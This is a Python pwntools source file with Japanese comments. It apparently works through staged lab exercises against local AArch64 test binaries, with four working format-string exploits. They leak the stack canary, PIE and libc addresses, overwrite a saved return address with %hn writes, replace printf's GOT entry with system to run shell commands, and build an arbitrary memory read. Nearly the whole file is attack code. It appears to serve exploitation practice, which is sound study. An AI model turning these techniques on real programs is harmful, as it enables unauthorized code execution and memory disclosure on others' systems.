"""書式文字列の段階（5 / 12 / 15 / 19）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから

def run_level5() -> bool:
    elf = ELF("./hello_aarch64_fmt", checksec=False)
    win_off = elf.symbols["gadget_exec_cmd"]

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt")
        canary, ret = leak_fmt(io)          # 同じプロセスから漏らす
        if canary is None:
            io.close()
            continue
        pie = pie_from_ret(elf, ret)
        win = pie + win_off
        payload = b"A" * 256 + p64(canary) + p64(0) + p64(win)
        if not clean(payload[256:]):
            log.info(f"attempt {attempt}: 空白バイト混入、プロセスごとやり直し")
            io.close()
            continue
        log.success(f"canary={canary:#x} pie={pie:#x} win={win:#x} (attempt {attempt})")
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-300:])
        return "PWNED_AARCH64" in out
    return False


def run_level12() -> bool:
    """書式文字列の「書き込み」側。%hn で戻り先（vuln の保存 x30）を書き換える。

    リークだけの Lv5 に対して、こちらは書く段階。Full RELRO なので GOT は狙えず、
    スタック上の戻り先を直接壊すことになる。

      1) %42$p（x29）と %43$p（戻り先）でスタックと PIE を得る。buf = x29 - 280
      2) buf+64 以降に「書き込み先アドレス」を並べる（arg 17,18,19 になる）
      3) %<値>c%17$hn ... で戻り先（buf+272）の下位 3 ハーフワードを gadget_exec_cmd に
    """
    elf = ELF("./hello_aarch64_fmt", checksec=False)

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt")
        io.sendline(b"%42$p.%43$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            x29, ret = (int(v, 16) for v in line.split("."))
        except ValueError:
            io.close()
            continue
        buf = x29 - 280
        pie = pie_from_ret(elf, ret)
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        tgt = pie + elf.symbols["gadget_exec_cmd"]
        # 上位 2 バイトは 0x0000 のままなので 3 ハーフだけ書く。ポインタは buf+64 に並べる。
        payload = fmtpayload.build_payload(
            tgt, [buf + 272 + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"buf={buf:#x} pie={pie:#x} tgt={tgt:#x} (attempt {attempt}, payload={len(payload)}B)")
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-150:])
        return "PWNED_AARCH64" in out
    return False


def run_level15() -> bool:
    """部分 RELRO の GOT を書式文字列で書き換える。

    Full RELRO（Lv12 の題材）では GOT が読み取り専用になるので、書けるのはスタックの
    戻り先だけだった。`-Wl,-z,relro,-z,lazy` にすると GOT が書けるようになるので、
    `printf@got` を `system` に差し替えてしまえる。次の `printf(buf)` が `system(buf)`
    になって、入力がそのままコマンドとして走る。

    リークは3つ。%41$p が canary、%43$p が main+0xc（PIE）、%45$p が libc の戻り先。
    """
    elf = ELF("./hello_aarch64_fmt_lazy", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    LIBC_OFF = 0x22f1c        # %45$p の値の libc 先頭からのオフセット（実測）

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt_lazy")
        io.sendline(b"%41$p.%43$p.%45$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = pie_from_ret(elf, ret_v)
        libc_base = libc_v - LIBC_OFF
        if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        # 上位 2 バイトは 0 のままなので 3 ハーフ。ポインタは buf+64（17 番目以降の引数）。
        payload = fmtpayload.build_payload(
            system, [got + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} system={system:#x} (attempt {attempt})")
        io.sendline(payload)
        io.recvline(timeout=3)              # 書き込みの echo
        io.sendline(b"id")                  # scanf("%s") なので空白なしの1語
        out = io.recvall(timeout=4).decode(errors="replace")
        print(out[-200:])
        # コマンドは printf(buf) 経由で走るので、echo ではなく id の出力で判定する
        return "uid=" in out
    return False


def run_level19() -> bool:
    """%s で任意の場所を読む。

    printf の可変長引数は 9 個目からスタックから取られる。この題材では buf+64 が
    17 番目の引数なので、そこに読みたいアドレスを 8 バイト置けば `%17$s` が
    その場所の文字列（生バイト）を出してくれる。scanf("%s") は空白でしか切れないので、
    アドレスに含まれる NUL はそのまま置ける（0x09〜0x0d と 0x20 だけが禁じ手）。
    """
    elf = ELF("./hello_aarch64_fmt", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    
    def read_at(io, addr):
        fmt = b"%17$s|"
        # 埋めは NUL にする。scanf は NUL を普通のバイトとして書くので、
        # printf 側は書式文字列の直後で止まり、余計な A やポインタが混ざらない。
        payload = fmt + b"\x00" * (64 - len(fmt)) + p64(addr)
        if not clean(payload):
            return None                      # アドレスに空白バイトが混じった
        io.sendline(payload)
        out = io.recvuntil(b"|", timeout=3)[:-1]
        io.recvline(timeout=1)               # putchar('\n') の分を捨てる
        return out if out else None

    for attempt in range(1, 16):
        io = process("./hello_aarch64_fmt")
        canary, ret = leak_fmt(io)
        if canary is None:
            io.close()
            continue
        pie = pie_from_ret(elf, ret)

        got_printf = pie + elf.got["printf"]
        raw = read_at(io, got_printf)
        if raw is None or len(raw) < 6:
            io.close()
            continue
        printf_addr = int.from_bytes(raw[:8].ljust(8, b"\x00"), "little")
        base_libc = printf_addr - libc.symbols["printf"]
        if base_libc & 0xFFF:
            io.close()
            continue

        magic = read_at(io, base_libc)        # libc の先頭は \x7fELF のはず
        if magic is None or not magic.startswith(b"\x7fELF"):
            # 2 回目の読みが噛み合わなかった（前の出力の取りこぼし等）。プロセスごとやり直す
            log.info(f"attempt {attempt}: libc 先頭が読めなかった（{magic[:4] if magic else None!r}）")
            io.close()
            continue
        log.success(f"pie={pie:#x} printf@got={got_printf:#x} -> {printf_addr:#x} "
                    f"libc={base_libc:#x} (attempt {attempt})")
        print(f"libc 先頭 4 バイト: {magic[:4]!r}")
        io.close()
        return True
    return False
